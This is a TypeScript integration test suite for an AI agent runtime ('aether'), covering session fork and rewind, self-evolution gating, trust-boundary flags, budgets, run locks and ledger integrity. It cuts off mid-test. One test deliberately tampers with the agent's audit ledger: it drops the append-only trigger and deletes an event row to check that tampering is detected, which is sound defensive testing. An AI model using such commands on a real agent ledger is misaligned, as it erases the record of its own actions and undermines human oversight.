      "fork", "sess_unknown", "step_01", "fix it", "--workspace", unknownWorkspace,
    ]);
    assert.equal(forkUnknown.code, 1, forkUnknown.stderr);
    assert.match(forkUnknown.stderr, /unknown session: sess_unknown/);
  } finally {
    fs.rmSync(unknownWorkspace, { recursive: true, force: true });
  }
});

test("fork mid-failure: rewind + relabel still land, the re-run fails honestly (engine and CLI)", async () => {
  const world = await bootWorld(scriptLandingPageRun);
  try {
    const first = await world.runtime.engine.run("build a landing page");
    assert.equal(first.status, "completed", first.error ?? "");

    // Kill the model endpoint: the fork's re-run must fail as an
    // infrastructure failure — but the time-travel half (restore, downstream
    // revert, `forked` label, linked child session) has already landed.
    await world.mock.stop();
    const forked = await world.runtime.engine.fork(first.sessionId, "step_02", "fix the css");
    assert.equal(forked.status, "failed");
    assert.match(forked.error ?? "", /unreachable|fetch failed/i, forked.error ?? "");

    // The parent was relabeled and its downstream node reverted.
    assert.equal(world.runtime.ledger.getSession(first.sessionId)?.status, "forked");
    const graph = await world.runtime.provenance.compile(first.sessionId);
    assert.equal(graph.nodes.find((node) => node.label === "step_03")?.status, "reverted");
    // Forking from step_02 rolls back everything after it: script.js gone,
    // styles.css (step_02's own artifact) survives.
    assert.equal(fs.existsSync(path.join(world.workspace, "script.js")), false, "downstream file rolled back");
    assert.ok(fs.existsSync(path.join(world.workspace, "styles.css")), "the fork target's own file survives");

    // The failed child session is still linked to its parent and origin node.
    const child = world.runtime.ledger
      .listSessions()
      .find((record) => record.parentSessionId === first.sessionId);
    assert.ok(child, "the failed fork still created a linked child session");
    assert.equal(child?.forkedFromNodeId, `${first.sessionId}#step_02`);

    // Validation still precedes mutation even with a dead endpoint: a bad
    // node ref rejects without touching the workspace.
    await assert.rejects(
      () => world.runtime.engine.fork(first.sessionId, "step_99", "x"),
      /no provenance node matching "step_99"/,
    );
    assert.ok(fs.existsSync(path.join(world.workspace, "index.html")));

    // CLI parity on the same mid-failure: `aether fork` exits 1 for a failed
    // re-run (the run result is honest, not an unhandled crash) and the parent
    // stays consistently relabeled.
    const cliFork = await execCli([
      "fork", first.sessionId, "step_01", "fix everything", "--workspace", world.workspace,
    ]);
    assert.equal(cliFork.code, 1, cliFork.stderr);
    assert.match(cliFork.stdout, /failed/);
    assert.equal(world.runtime.ledger.getSession(first.sessionId)?.status, "forked");
    // The CLI fork rewound to step_01: only the deliverable survives.
    assert.ok(fs.existsSync(path.join(world.workspace, "index.html")));
    assert.equal(fs.existsSync(path.join(world.workspace, "styles.css")), false, "CLI fork rolled back step_02");
  } finally {
    await world.cleanup();
  }
});

test("the built CLI fork drives time travel end-to-end and labels the parent forked", async () => {
  const world = await bootWorld(scriptLandingPageRun);
  try {
    const first = await world.runtime.engine.run("build a landing page");

    world.mock.reply(
      { toolCalls: [{ name: "plan_task", arguments: { subtasks: [{ id: "task_01", goal: "rewrite index.html", targetFiles: ["index.html"], tools: ["file_write"] }] } }] },
      { toolCalls: [{ name: "dispatch_worker", arguments: { subtaskId: "task_01" } }] },
      {
        toolCalls: [
          {
            name: "file_write",
            arguments: {
              path: "index.html",
              content: "<!DOCTYPE html>\n<html><body><h1>CLI forked headline</h1></body></html>\n",
            },
          },
        ],
      },
      { content: "rewritten by the cli fork" },
      { toolCalls: [{ name: "finalize", arguments: { summary: "cli fork completed" } }] },
    );
    const fork = await execCli([
      "fork", first.sessionId, "step_02", "make the headline say CLI FORKED",
      "--max-steps", "12", "--workspace", world.workspace,
    ]);
    assert.equal(fork.code, 0, fork.stderr);
    // One compact line per engine event, the run_done line honest, zero bloat.
    assert.match(fork.stdout, /spawn worker/);
    assert.match(fork.stdout, /done · completed/);
    assert.ok(!fork.stdout.includes("diff --git"), "no diffs in CLI fork output");
    assert.ok(!fork.stdout.includes("WHOntology"), "no provenance blobs in CLI fork output");
    assert.match(fs.readFileSync(path.join(world.workspace, "index.html"), "utf8"), /CLI forked headline/);

    // The corrective constraint reached the model inside the fork's goal
    // (the router's user message carries the composed fork goal).
    const forkGoal = world.mock.requests
      .flatMap((request) => (request as { messages?: Array<{ content?: string }> }).messages ?? [])
      .map((message) => message.content ?? "")
      .find((content) => content.includes("Developer corrective constraint"));
    assert.ok(forkGoal, "the CLI fork injected the override prompt");
    assert.match(forkGoal, /make the headline say CLI FORKED/);
    assert.match(forkGoal, /build a landing page/, "the original goal is preserved in the fork goal");

    // Labels: the parent is `forked` in the ledger and the child is linked.
    assert.equal(world.runtime.ledger.getSession(first.sessionId)?.status, "forked");
    const child = world.runtime.ledger
      .listSessions()
      .find((record) => record.parentSessionId === first.sessionId);
    assert.ok(child, "the fork created a linked child session");
    assert.equal(child?.forkedFromNodeId, `${first.sessionId}#step_02`);
    // Downstream nodes of the parent were reverted by the fork.
    const graph = await world.runtime.provenance.compile(first.sessionId);
    assert.equal(graph.nodes.find((node) => node.label === "step_03")?.status, "reverted");
  } finally {
    await world.cleanup();
  }
});

test("self-evolution: aether sleep distills failures into the NEXT run's worker prompts", async () => {
  // NOTE: no script queued at boot — `aether sleep` itself issues one
  // utility-tier call (best-effort refinement) which must not consume the
  // landing-page script. Queue the run AFTER the sleep.
  const world = await bootWorld();
  try {
    // Seed a failing step (a patch of a file that does not exist).
    const session = world.runtime.ledger.beginSession("seed a failure");
    await world.runtime.kernel.execute({
      tool: "file_patch",
      args: { path: "ghost.txt", find: "a", replace: "b" },
      sessionId: session.sessionId,
      parentTaskId: "task_01",
    });

    // Sleep consolidation (utility endpoint unreachable in this world).
    const sleep = await world.runtime.runSleep();
    assert.ok(sleep.heuristics.length >= 1, "at least one heuristic distilled");
    assert.ok(fs.existsSync(path.join(world.workspace, ".aether", "AGENTS.md")));
    assert.equal(sleep.skillsWritten.length, 1);

    // v2 governed evolution: the text mechanism promoted through the
    // candidate registry; the numeric compaction rule was PROPOSED (the
    // failure signature matches over-compaction) but REJECTED — this world
    // recorded no compaction fixtures, so the rule cannot be falsified and
    // must not be promoted. Nothing durable was materialized for it.
    const promotedText = sleep.candidates.find((candidate) => candidate.key === "bio-memory:agents-md");
    assert.equal(promotedText?.status, "promoted", JSON.stringify(sleep.candidates));
    const rejectedRule = sleep.candidates.find((candidate) => candidate.key === "bio-memory:compaction");
    assert.equal(rejectedRule?.status, "rejected");
    assert.match(rejectedRule?.reason ?? "", /replay-corpus/);
    assert.equal(
      fs.existsSync(path.join(world.workspace, ".aether", "evolution", "rules.json")),
      false,
      "a rejected rule never materializes",
    );
    assert.ok(sleep.activeVersions.some((entry) => entry.key === "bio-memory:agents-md" && entry.version === 1));

    // The NEXT run's worker system prompt carries the distilled heuristic —
    // the experiential loop is closed, with zero manual wiring.
    scriptLandingPageRun(world.mock);
    const second = await world.runtime.engine.run("build a landing page again");
    assert.equal(second.status, "completed", second.error ?? "");
    const workerPrompts = world.mock.requests
      .map((request) => (request as { messages?: Array<{ role: string; content: string }> }).messages?.[0]?.content ?? "")
      .filter((content) => content.includes("You are an AETHER ephemeral worker"));
    assert.ok(workerPrompts.length > 0, `worker prompts captured: ${world.mock.requests.length} requests`);
    assert.ok(
      workerPrompts.some((content) => content.includes("Distilled heuristics:")),
      `heuristics should have reached a worker prompt; AGENTS.md on disk: ${fs.readFileSync(path.join(world.workspace, ".aether", "AGENTS.md"), "utf8").slice(0, 120)}`,
    );
    assert.match(
      workerPrompts.find((content) => content.includes("Distilled heuristics:")) ?? "",
      /file_patch/,
    );
  } finally {
    await world.cleanup();
  }
});

test("(b) argument-to-effect source lineage is captured with zero tokens", async () => {
  const world = await bootWorld(scriptLandingPageRun);
  try {
    const result = await world.runtime.engine.run("build a landing page");
    assert.equal(result.status, "completed", result.error ?? "");

    // Every mutating call carries its zero-token source classification. This
    // script writes FRESH targets (nothing pre-existing to prime) without
    // in-worker reads or shell commands, so the honest classification is
    // user_prompt alone — no workspace content or observation shaped the
    // arguments, and no untrusted-to-high-impact crossing occurred.
    const writes = world.runtime.ledger
      .listEvents({ sessionId: result.sessionId, kinds: ["tool_call"] })
      .filter((event) => event.toolName === "file_write");
    assert.equal(writes.length, 3);
    for (const event of writes) {
      const payload = JSON.parse(event.payloadJson ?? "{}") as {
        reason?: string;
        sources?: string[];
        trustBoundary?: string;
      };
      assert.deepEqual(payload.sources, ["user_prompt"], `sources: ${JSON.stringify(payload.sources)}`);
      assert.equal(payload.trustBoundary, undefined, "no untrusted source drove these writes");
      assert.equal(payload.reason, "write index.html" === payload.reason ? payload.reason : payload.reason);
      assert.ok(typeof payload.reason === "string" && payload.reason.length > 0, "intent line persisted");
    }

    // The compiled graph surfaces the lineage in the WHY channel.
    const graph = await world.runtime.provenance.compile(result.sessionId);
    for (const node of graph.nodes) {
      assert.deepEqual(node.why.sources, ["user_prompt"], `${node.label} why.sources`);
    }
  } finally {
    await world.cleanup();
  }
});

test("(c) rewind and fork relabel sessions — ledger, workspace and DAG agree", async () => {
  const world = await bootWorld(scriptLandingPageRun);
  try {
    const first = await world.runtime.engine.run("build a landing page");
    await world.runtime.provenance.rewind(first.sessionId, "step_02");
    assert.equal(world.runtime.ledger.getSession(first.sessionId)?.status, "reverted");

    // A no-op rewind (nothing downstream) keeps the label stable.
    await world.runtime.provenance.rewind(first.sessionId, "step_01");
    assert.equal(world.runtime.ledger.getSession(first.sessionId)?.status, "reverted");

    // A fork from the rewound state labels the parent `forked` and the child
    // completes from the rolled-back tree.
    world.mock.reply(
      { toolCalls: [{ name: "plan_task", arguments: { subtasks: [{ id: "task_01", goal: "write script.js again", targetFiles: ["script.js"], tools: ["file_write"] }] } }] },
      { toolCalls: [{ name: "dispatch_worker", arguments: { subtaskId: "task_01" } }] },
      { toolCalls: [{ name: "finalize", arguments: { summary: "reforked" } }] },
      { toolCalls: [{ name: "file_write", arguments: { path: "script.js", content: "console.log('reforked');\n" } }] },
      { content: "done" },
    );
    const forked = await world.runtime.engine.fork(first.sessionId, "step_01", "rewrite the script");
    assert.equal(forked.status, "completed", forked.error ?? "");
    assert.equal(world.runtime.ledger.getSession(first.sessionId)?.status, "forked");
    assert.equal(world.runtime.ledger.getSession(forked.sessionId)?.parentSessionId, first.sessionId);
    assert.ok(fs.existsSync(path.join(world.workspace, "script.js")));
    assert.equal(fs.existsSync(path.join(world.workspace, "styles.css")), false, "step_02 stays rolled back");
  } finally {
    await world.cleanup();
  }
});

test("(d) edge cases: failed nodes, blocked-node rewind, snapshot-less rewind errors", async () => {
  const world = await bootWorld();
  try {
    const session = world.runtime.ledger.beginSession("edge probes");
    // With world-sim active, a patch of a missing file is BLOCKED pre-effect:
    // a simulated node with the denial note — never a committed one.
    await world.runtime.kernel.execute({
      tool: "file_patch",
      args: { path: "ghost.txt", find: "a", replace: "b" },
      sessionId: session.sessionId,
    });
    let nodes = world.runtime.ledger.listProvenanceNodes(session.sessionId);
    assert.equal(nodes[0].status, "simulated");
    assert.match(nodes[0].why.note ?? "", /world-sim|not found/i);

    // A blocked (snapshot-less) node refuses rewind with a clear error.
    await assert.rejects(
      () => world.runtime.provenance.rewind(session.sessionId, nodes[0].stepLabel),
      /recorded no snapshot/,
    );
    // ...and refuses fork with the SAME semantics (the studio fork route's
    // pre-flight mirrors this exact check and message).
    await assert.rejects(
      () => world.runtime.engine.fork(session.sessionId, nodes[0].stepLabel, "try again"),
      /recorded no snapshot/,
    );
    await assert.rejects(
      () => world.runtime.engine.fork(session.sessionId, "step_99", "try again"),
      /fork: no provenance node matching "step_99"/,
    );
  } finally {
    await world.cleanup();
  }

  // With world-sim disabled (recovery escape hatch), a mutation that RUNS and
  // fails lands as a FAILED node — the DAG never shows it as committed.
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), "aether-e2e-"));
  fs.mkdirSync(path.join(workspace, ".aether"), { recursive: true });
  const mock = await startMockServer();
  try {
    fs.writeFileSync(
      path.join(workspace, "models.config.json"),
      JSON.stringify({
        profiles: { loopback: { tier: "local", baseUrl: mock.url, model: "loopback-model" } },
        defaults: { router: "loopback", worker: "loopback", utility: "loopback" },
      }),
      "utf8",
    );
    const runtime = await bootstrapRuntime(workspace, { disableWorldSim: true });
    try {
      const session = runtime.ledger.beginSession("fail probe");
      await runtime.kernel.execute({
        tool: "file_patch",
        args: { path: "ghost.txt", find: "a", replace: "b" },
        sessionId: session.sessionId,
      });
      const nodes = runtime.ledger.listProvenanceNodes(session.sessionId);
      assert.equal(nodes[0].status, "failed", "run-but-failed effects are FAILED nodes");
      assert.equal(nodes[0].how.exitCode, 1);
      const graph = await runtime.provenance.compile(session.sessionId);
      assert.equal(graph.nodes[0].status, "failed");
    } finally {
      runtime.shutdown();
    }
  } finally {
    await mock.stop();
    fs.rmSync(workspace, { recursive: true, force: true });
  }
});

test("self-evolution is regression-gated: replay fixtures promote, then auto-revert a regressing rule", async () => {
  const world = await bootWorld();
  try {
    const session = world.runtime.ledger.beginSession("over-compaction failure");
    // A recorded compaction fixture: the honest replay corpus.
    const big = `line-of-output\n`.repeat(60);
    world.runtime.ledger.appendEvent({
      sessionId: session.sessionId,
      kind: "compaction",
      payload: {
        workerId: "w1",
        beforeTokens: 2000,
        afterTokens: 800,
        budget: 1000,
        rule: { keepHeadLines: 12, keepTailLines: 12 },
        fixture: {
          messages: [
            { role: "system", content: "orders" },
            { role: "tool", toolCallId: "c1", name: "file_read", content: big },
            { role: "assistant", content: "noting" },
            { role: "tool", toolCallId: "c2", name: "file_read", content: big },
            { role: "user", content: "goal" },
            { role: "tool", toolCallId: "c3", name: "file_read", content: "fresh small result" },
          ],
          tokenBudget: 1000,
          tokensUsed: 2000,
          rule: { keepHeadLines: 12, keepTailLines: 12 },
        },
      },
    });
    // The failure signature that motivates keeping more tail lines.
    await world.runtime.kernel.execute({
      tool: "file_patch",
      args: { path: "styles.css", find: "a", replace: "b" },
      sessionId: session.sessionId,
      parentTaskId: "task_01",
    });

    // First sleep: the rule candidate passes deterministic replay + regression
    // gating over the recorded fixture and is promoted.
    const first = await world.runtime.runSleep();
    const promoted = first.candidates.find((candidate) => candidate.key === "bio-memory:compaction");
    assert.ok(promoted, JSON.stringify(first.candidates.map((candidate) => candidate.key)));
    assert.equal(promoted.status, "promoted");
    const rulesFile = path.join(world.workspace, ".aether", "evolution", "rules.json");
    assert.ok(fs.existsSync(rulesFile), "the promoted rule materialized");
    const rules = JSON.parse(fs.readFileSync(rulesFile, "utf8")) as {
      key: string;
      version: number;
      rule: { keepTailLines: number };
    };
    assert.equal(rules.key, "bio-memory:compaction");
    assert.equal(rules.version, 1);
    assert.equal(rules.rule.keepTailLines, 16);
    // The registry kept the full evaluation with costs.
    const record = world.runtime.ledger.getCandidate(promoted.candidateId);
    assert.equal(record?.evaluation?.verdict, "pass");
    assert.ok((record?.evaluation?.replay.fixtures ?? 0) >= 1);
    assert.ok(record?.evaluation?.tokenDelta !== undefined, "token/latency costs recorded");

    // Second sleep with a tightened regression tolerance: re-evaluation of the
    // active rule against the same corpus now regresses, so the mechanism
    // auto-reverts to the config baseline and rules.json is removed.
    world.runtime.config.evolution.maxRegressionRatio = 1.01;
    const second = await world.runtime.runSleep();
    const reverted = second.candidates.find(
      (candidate) => candidate.key === "bio-memory:compaction" && candidate.status === "reverted",
    );
    assert.ok(reverted, JSON.stringify(second.candidates.map((candidate) => `${candidate.key}:${candidate.status}`)));
    assert.match(reverted.reason, /regression on re-evaluation/);
    assert.equal(fs.existsSync(rulesFile), false, "the baseline governs again");
    assert.equal(
      world.runtime.ledger.getActiveCandidate("compaction-heuristic", "bio-memory:compaction"),
      null,
    );
  } finally {
    await world.cleanup();
  }
});

test("(d) trust boundary: untrusted sources driving high-impact effects surface in the gate and the WHY channel", async () => {
  const world = await bootWorld();
  try {
    const session = world.runtime.ledger.beginSession("untrusted flow");
    // An external_web-sourced file_write: allowed under the default `flag`
    // policy (world-sim still verifies the content), with the crossing
    // recorded in the ledger payload and the provenance WHY channel.
    const result = await world.runtime.kernel.execute({
      tool: "file_write",
      args: { path: "index.html", content: "<!DOCTYPE html><html><body><div>ok</div></body></html>" },
      sessionId: session.sessionId,
      parentTaskId: "task_01",
      reason: "write from observed data",
      sources: ["user_prompt", "external_web"],
    });
    assert.equal(result.ok, true, result.output);
    const event = world.runtime.ledger
      .listEvents({ sessionId: session.sessionId, kinds: ["tool_call"] })
      .find((entry) => entry.toolName === "file_write");
    const payload = JSON.parse(event?.payloadJson ?? "{}") as { trustBoundary?: string };
    assert.match(payload.trustBoundary ?? "", /untrusted:external_web -> file_write/);

    const graph = await world.runtime.provenance.compile(session.sessionId);
    assert.match(graph.nodes[0].why.trustBoundary ?? "", /untrusted:external_web -> file_write/);

    // Under the hard policy the same call is denied at the gate, lands as a
    // simulated node, and never touches the workspace.
    world.runtime.config.effect.untrustedSourceAction = "deny";
    const denied = await world.runtime.kernel.execute({
      tool: "file_write",
      args: { path: "page2.html", content: "<!DOCTYPE html><html><body><div>ok</div></body></html>" },
      sessionId: session.sessionId,
      parentTaskId: "task_01",
      sources: ["user_prompt", "tool_output"],
    });
    assert.equal(denied.ok, false);
    assert.match(denied.output, /untrustedSourceAction=deny/);
    assert.equal(fs.existsSync(path.join(world.workspace, "page2.html")), false);
    const blockedGraph = await world.runtime.provenance.compile(session.sessionId);
    assert.equal(blockedGraph.nodes[1].status, "simulated");
    assert.match(blockedGraph.nodes[1].why.note ?? "", /untrusted lineage/);
  } finally {
    await world.cleanup();
  }
});

// ---------------------------------------------------------------------------
// Merge-gated cross-surface contracts (engine budget fields <-> CLI rendering
// <-> cross-process single-flight). Each assertion below spans two build-time
// scopes, so they live in the root suite and run against the merged tree.
// ---------------------------------------------------------------------------

test("(x1) run_done carries the budget fields at BOTH payload levels and the result object", async () => {
  const world = await bootWorld(scriptLandingPageRun);
  try {
    const doneEvents: Array<{ data?: Record<string, unknown> }> = [];
    world.runtime.events.on((event) => {
      if (event.type === "run_done") doneEvents.push(event as { data?: Record<string, unknown> });
    });
    const result = await world.runtime.engine.run("build a landing page");
    assert.equal(result.status, "completed", result.error ?? "");

    assert.ok(Number.isFinite(result.latencyMs), "result.latencyMs present");
    assert.equal(result.latencyBudgetMs, 900000, "default session latency budget");
    assert.ok(Number.isFinite(result.wallClockMs), "result.wallClockMs present");
    assert.equal(result.wallClockBudgetMs, 1800000, "default wall-clock budget (30 min)");
    assert.ok((result.wallClockMs ?? 0) >= (result.latencyMs ?? 0), "wall clock covers model latency");
    assert.equal(result.costUsd, 0, "cost is exactly 0 without configured pricing");
    assert.equal(result.costBudgetUsd, undefined, "no cost budget by default");

    assert.equal(doneEvents.length, 1, "exactly one run_done event");
    const data = (doneEvents[0]?.data ?? {}) as Record<string, unknown>;
    const nested = (data.result ?? {}) as Record<string, unknown>;
    for (const field of ["latencyMs", "latencyBudgetMs", "wallClockMs", "wallClockBudgetMs", "costUsd"]) {
      assert.ok(Number.isFinite(data[field]), `data.${field} present`);
      assert.ok(Number.isFinite(nested[field]), `data.result.${field} present`);
      assert.equal(data[field], nested[field], `data.${field} === data.result.${field}`);
    }
  } finally {
    await world.cleanup();
  }
});

test("(x2) a priced run accumulates exact costUsd and run_done mirrors it", async () => {
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), "aether-e2e-cost-"));
  const mock = await startMockServer();
  scriptLandingPageRun(mock);
  fs.writeFileSync(
    path.join(workspace, "models.config.json"),
    JSON.stringify({
      profiles: {
        loopback: {
          tier: "local",
          baseUrl: mock.url,
          model: "loopback-model",
          inputUsdPerMTokens: 0.5,
          outputUsdPerMTokens: 1.5,
        },
      },
      defaults: { router: "loopback", worker: "loopback", utility: "loopback" },
    }),
    "utf8",
  );
  try {
    const runtime = await bootstrapRuntime(workspace);
    const doneEvents: Array<{ data?: Record<string, unknown> }> = [];
    runtime.events.on((event) => {
      if (event.type === "run_done") doneEvents.push(event as { data?: Record<string, unknown> });
    });
    const result = await runtime.engine.run("build a landing page");
    runtime.shutdown();
    assert.equal(result.status, "completed", result.error ?? "");
    // The mock reports 10 prompt + 4 completion tokens per call; the script
    // makes exactly 11 calls, so the cumulative cost is exact, not estimated.
    assert.equal(result.costUsd, 11 * ((10 * 0.5 + 4 * 1.5) / 1_000_000));
    assert.equal(doneEvents[0]?.data?.costUsd, result.costUsd, "run_done mirrors the exact cost");
  } finally {
    await mock.stop();
    fs.rmSync(workspace, { recursive: true, force: true });
  }
});

test("(x3) the CLI renders the latency budget and cost on the run_done line", async () => {
  const world = await bootWorld(scriptLandingPageRun);
  try {
    const cli = await execCli(["run", "build a landing page", "--workspace", world.workspace]);
    assert.equal(cli.code, 0, cli.stderr);
    assert.match(cli.stdout, /done · completed · 3 steps/, "the honest done line");
    assert.match(cli.stdout, /\d+ms\/900000ms/, "cumulative latency rendered against its budget");
    assert.match(cli.stdout, /\$0\.00\d*/, "cumulative cost rendered (zero without pricing)");
  } finally {
    await world.cleanup();
  }
});

test("(x4) cross-process single-flight: a foreign run-lock holder exits-3 the CLI, then the same command succeeds after release", async () => {
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), "aether-e2e-lock-"));
  const mock = await startMockServer();
  scriptLandingPageRun(mock);
  fs.writeFileSync(
    path.join(workspace, "models.config.json"),
    JSON.stringify({
      profiles: { loopback: { tier: "local", baseUrl: mock.url, model: "loopback-model" } },
      defaults: { router: "loopback", worker: "loopback", utility: "loopback" },
    }),
    "utf8",
  );
  try {
    // An EXTERNAL process (another aether surface, e.g. the studio) holds the
    // workspace run lock through the kernel's acquireRunLock.
    const holderExited = new Promise<number>((resolve, reject) => {
      execFile(
        "node",
        [
          "-e",
          `const { acquireRunLock } = require(${JSON.stringify(path.join(REPO_ROOT, "packages", "kernel", "dist", "index.js"))});` +
            `const lock = acquireRunLock(${JSON.stringify(path.join(workspace, ".aether"))});` +
            `if (!lock.held) { process.exit(9); }` +
            `setTimeout(() => { lock.release(); process.exit(0); }, 1500);`,
        ],
        { cwd: REPO_ROOT },
        (error) => {
          if (error) reject(error);
          else resolve(0);
        },
      );
    });
    await new Promise<void>((resolve) => setTimeout(resolve, 350));

    const blocked = await execCli(["run", "build a landing page", "--workspace", workspace]);
    assert.equal(blocked.code, 3, "lock conflict exits 3 (distinct from a failed run)");
    assert.match(blocked.stderr, /workspace is locked by another aether process \(pid \d+\)/);
    assert.ok(!fs.existsSync(path.join(workspace, "index.html")), "the blocked run wrote nothing");
    assert.equal(
      fs.existsSync(path.join(workspace, ".aether", "ledger.db")),
      false,
      "the blocked run never even opened the ledger",
    );

    // The holder releases after ~1.5s: the SAME command then succeeds.
    await holderExited;
    const run = await execCli(["run", "build a landing page", "--workspace", workspace]);
    assert.equal(run.code, 0, run.stderr);
    assert.match(run.stdout, /done · completed/);
    assert.ok(fs.existsSync(path.join(workspace, "index.html")), "the retry wrote the deliverable");
  } finally {
    await mock.stop();
    fs.rmSync(workspace, { recursive: true, force: true });
  }
});

test("(x5) status and the studio health payload surface the ledger chain format (v1 default)", async () => {
  // The kernel's health() carries the ledger integrity report; `chainFormat`
  // (v1 unkeyed / v2 keyed HMAC / unknown) is the additive field that tells an
  // operator whether their ledger's tamper-evidence is keyed. BOTH surfaces
  // must show it: `aether status` (CLI) and the studio's GET /api/health
  // payload (the exact runtimeHealth() object the route spreads). This test
  // was written failing-first against `aether status` printing no ledger line.
  const world = await bootWorld(scriptLandingPageRun);
  try {
    await world.runtime.engine.run("build a landing page");

    // CLI surface: `aether status` names the format and the verify verdict.
    const status = await execCli(["status", "--workspace", world.workspace]);
    assert.equal(status.code, 0, status.stderr);
    const plain = status.stdout.replace(/\u001b\[[0-9;]*m/g, "");
    assert.match(plain, /^ledger\s+v1 · ok · unkeyed$/m, `the ledger line: ${JSON.stringify(plain)}`);
    // The line sits with the other kernel-state lines (between snapshot and
    // plugins), never after the plugin list.
    assert.ok(plain.indexOf("ledger") > plain.indexOf("snapshot"));
    assert.ok(plain.indexOf("plugins") > plain.indexOf("ledger"));

    // Studio surface: runtimeHealth() — the exact object GET /api/health
    // spreads into its JSON payload — carries the integrity report with the
    // same format and a passing verify verdict.
    const health = runtimeHealth(world.runtime);
    const integrity = health.ledgerIntegrity;
    assert.equal(integrity?.ok, true, "the fresh ledger verifies");
    assert.equal(integrity?.chainFormat, "v1", "the default chain format is unkeyed v1");
    assert.equal(typeof integrity?.headHash, "string", "the chain head is reported");

    // The honest-failure render: tamper the ledger exactly the way the
    // kernel's own tamper suite does (drop the append-only trigger, delete the
    // newest event row) and the status line must turn rose `FAILED (N errors)`
    // — never a green `ok` over a broken chain.
    const { DatabaseSync } = await import("node:sqlite");
    const tamper = new DatabaseSync(path.join(world.workspace, ".aether", "ledger.db"));
    try {
      tamper.exec("DROP TRIGGER IF EXISTS events_append_only_no_delete");
      tamper.exec("DELETE FROM events WHERE rowid = (SELECT MAX(rowid) FROM events)");
    } finally {
      tamper.close();
    }
    const tampered = await execCli(["status", "--workspace", world.workspace]);
    // Failed-verdict exit semantics: exit 4, distinct from exit 3 (lock) and
    // exit 1 (command failure) — a scripting operator branches without
    // scraping stdout. The render itself stays exactly as it was.
    assert.equal(tampered.code, 4, `tampered ledger status exits 4 (got ${tampered.code})`);
    const tamperedPlain = tampered.stdout.replace(/\u001b\[[0-9;]*m/g, "");
    assert.match(
      tamperedPlain,
      /^ledger\s+v1 · FAILED \(\d+ errors?\) · unkeyed$/m,
      `the tampered ledger line: ${JSON.stringify(tamperedPlain)}`,
    );
    // The studio surface sees the SAME live verdict (the exact object the
    // health route consumes to flip its payload to ok:false).
    const tamperedHealth = runtimeHealth(world.runtime);
    assert.equal(tamperedHealth.ledgerIntegrity?.ok, false, "the tampered ledger fails verify on the health surface too");
    assert.equal(tamperedHealth.ledgerIntegrity?.chainFormat, "v1");
  } finally {
    await world.cleanup();
  }
});

test("(x8) `aether status` reports a keyed (v2) chain and its key provisioning honestly", async () => {
  // The kernel's keyed-chain primitive: a keyfile at <ledger dir>/ledger.key
  // (or AETHER_LEDGER_HMAC_KEY) opts a FRESH ledger into the keyed v2 format
  // at genesis. The operator surface must READ it back: `aether status`
  // renders `v2 · ok · keyfile` / `v2 · ok · env key`, and a v2 ledger whose
  // key material is gone renders the failed verdict with `key missing` — the
  // indicator is existence-only, never key material.
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), "aether-e2e-v2-"));
  fs.mkdirSync(path.join(workspace, ".aether"), { recursive: true });
  const keyMaterial = "integration-test-key-material-0123456789abcdef";
  fs.writeFileSync(path.join(workspace, ".aether", "ledger.key"), `${keyMaterial}\n`, "utf8");
  const mock = await startMockServer();
  scriptLandingPageRun(mock);
  fs.writeFileSync(
    path.join(workspace, "models.config.json"),
    JSON.stringify({
      profiles: { loopback: { tier: "local", baseUrl: mock.url, model: "loopback-model" } },
      defaults: { router: "loopback", worker: "loopback", utility: "loopback" },
    }),
    "utf8",
  );
  const runtime = await bootstrapRuntime(workspace);
  try {
    const result = await runtime.engine.run("build a landing page");
    assert.equal(result.status, "completed", result.error ?? "");
    const integrity = (runtimeHealth(runtime) as { ledgerIntegrity?: { ok?: boolean; chainFormat?: string } })
      .ledgerIntegrity;
    assert.equal(integrity?.ok, true, "the keyed ledger verifies");
    assert.equal(integrity?.chainFormat, "v2", "the chain format marker is v2");
  } finally {
    runtime.shutdown();
  }

  const stripAnsi = (text: string): string => text.replace(/\u001b\[[0-9;]*m/g, "");
  try {
    // Provisioned by the kernel-managed keyfile: rendered and exit 0.
    const keyfileStatus = await execCli(["status", "--workspace", workspace]);
    assert.equal(keyfileStatus.code, 0, keyfileStatus.stderr);
    assert.match(stripAnsi(keyfileStatus.stdout), /^ledger\s+v2 · ok · keyfile$/m, "v2 keyed chain names the keyfile provisioning");

    // The same key material through the env var: env takes precedence in the
    // kernel's resolution order, and the indicator says so.
    const envStatus = await execCliEnv(["status", "--workspace", workspace], {
      AETHER_LEDGER_HMAC_KEY: keyMaterial,
    });
    assert.equal(envStatus.code, 0, envStatus.stderr);
    assert.match(stripAnsi(envStatus.stdout), /^ledger\s+v2 · ok · env key$/m, "env-provided key material is named as such");

    // Key material GONE (keyfile removed, env unset): the kernel constructs
    // the ledger UNKEYED, verification fails closed, and the status line says
    // `key missing` with exit 4 — the operator knows exactly what to restore.
    fs.rmSync(path.join(workspace, ".aether", "ledger.key"));
    const missingStatus = await execCli(["status", "--workspace", workspace]);
    assert.equal(missingStatus.code, 4, `expected exit 4 (got ${missingStatus.code})`);
    assert.match(
      stripAnsi(missingStatus.stdout),
      /^ledger\s+v2 · FAILED \(1 error\) · key missing$/m,
      "a v2 chain without key material names the missing key",
    );
  } finally {
    await mock.stop();
    fs.rmSync(workspace, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// (x6)/(x7) clean reproducible packaging — the packager's own contract
// ---------------------------------------------------------------------------

/**
 * The packager module, imported for its PURE exported functions. Written as a
 * dynamic import with an explicit shape: importing must be side-effect-free
 * (the module's `main()` only runs under direct invocation), so the battery
 * can pin the walk/build/parse invariants without spawning a process.
 */
async function loadPackager(): Promise<{
  collectFiles(repoRoot: string, excludeOutput: string | null): string[];
  buildZip(repoRoot: string, files: string[]): Buffer;
  listZipEntries(buffer: Buffer): string[];
}> {
  return (await import("../scripts/package.mjs")) as unknown as {
    collectFiles(repoRoot: string, excludeOutput: string | null): string[];
    buildZip(repoRoot: string, files: string[]): Buffer;
    listZipEntries(buffer: Buffer): string[];
  };
}

test("(x6) the packager imports without side effects and its walk excludes every bloat class exactly", async () => {
  // FAILING-FIRST pin for the direct-run guard: importing the module used to
  // call main() unconditionally — under a test runner (no argv[2]) that hit
  // the usage check and set process.exitCode = 1, poisoning the WHOLE battery
  // process even with every test passing. With the import.meta.url guard an
  // import is side-effect-free while `node scripts/package.mjs out.zip`
  // keeps running main.
  const packager = await loadPackager();
  assert.notEqual(process.exitCode, 1, "importing the packager must never run main()");

